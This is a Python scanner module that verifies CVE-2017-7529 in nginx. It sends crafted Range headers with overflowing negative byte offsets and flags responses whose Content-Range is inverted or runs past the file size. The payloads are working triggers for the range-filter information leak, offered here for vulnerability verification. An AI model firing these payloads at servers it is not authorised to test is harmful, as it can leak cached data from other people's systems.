"""CVE-2017-7529 — nginx range filter integer overflow (information leak).

Non-destructive probe: send a Range request that overlaps the end of the
response and look for the vulnerable sign — a 206 whose Content-Range
start exceeds the actual body length, or a response that echoes cache
prefix bytes. A patched nginx returns 416 or a normal 206 within bounds.
Applies to nginx only.
"""
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result


class CveNginxRange(AttackModule):
    name = "cve_verify_nginx_range"
    cve = "CVE-2017-7529"
    severity = "high"
    applies_to = ("nginx",)
    kind = "http"

    def check(self, target: str, session) -> Result:
        base = target.rstrip("/")
        st, hdrs, _ = session.get(base + "/")
        if st == 0:
            return Result(module=self.name, target=target, confirmed=False,
                          severity=self.severity, cve=self.cve,
                          evidence="no response from target")
        # send the crafted Range header
        payloads = [
            "bytes=-9223372036854775808",
            "bytes=0-100,-9223372036854775808",
            "bytes=-1,-9223372036854775808",
        ]
        last = ""
        for rng in payloads:
            st2, hdrs2, body2 = session.get(base + "/", headers={"Range": rng})
            cr = hdrs2.get("content-range", "") or ""
            last = f"status {st2}, Content-Range {cr or 'none'}"
            if st2 != 206:
                continue
            # detect inverted Content-Range (start > end) or a huge end beyond file size
            for part in cr.replace("bytes ", "").split(","):
                part = part.strip()
                if "/" in part:
                    rng_part, total = part.split("/", 1)
                    try:
                        total_n = int(total)
                    except ValueError:
                        total_n = 0
                    if "-" in rng_part:
                        try:
                            s, e = (int(x) for x in rng_part.split("-", 1))
                        except ValueError:
                            continue
                        if s > e or (total_n and e > total_n):
                            return Result(module=self.name, target=target, confirmed=True,
                                          severity=self.severity, cve=self.cve,
                                          evidence=f"206 overflow via {rng}: Content-Range {cr}")
            # multi-range multipart response with suspicious length > file
            if "multipart" in (hdrs2.get("content-type", "") or "").lower() and len(body2) > 8192:
                return Result(module=self.name, target=target, confirmed=True,
                              severity=self.severity, cve=self.cve,
                              evidence=f"206 multipart overflow via {rng}: body {len(body2)}b")
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity, cve=self.cve,
                      evidence=f"no overflow sign ({last})")
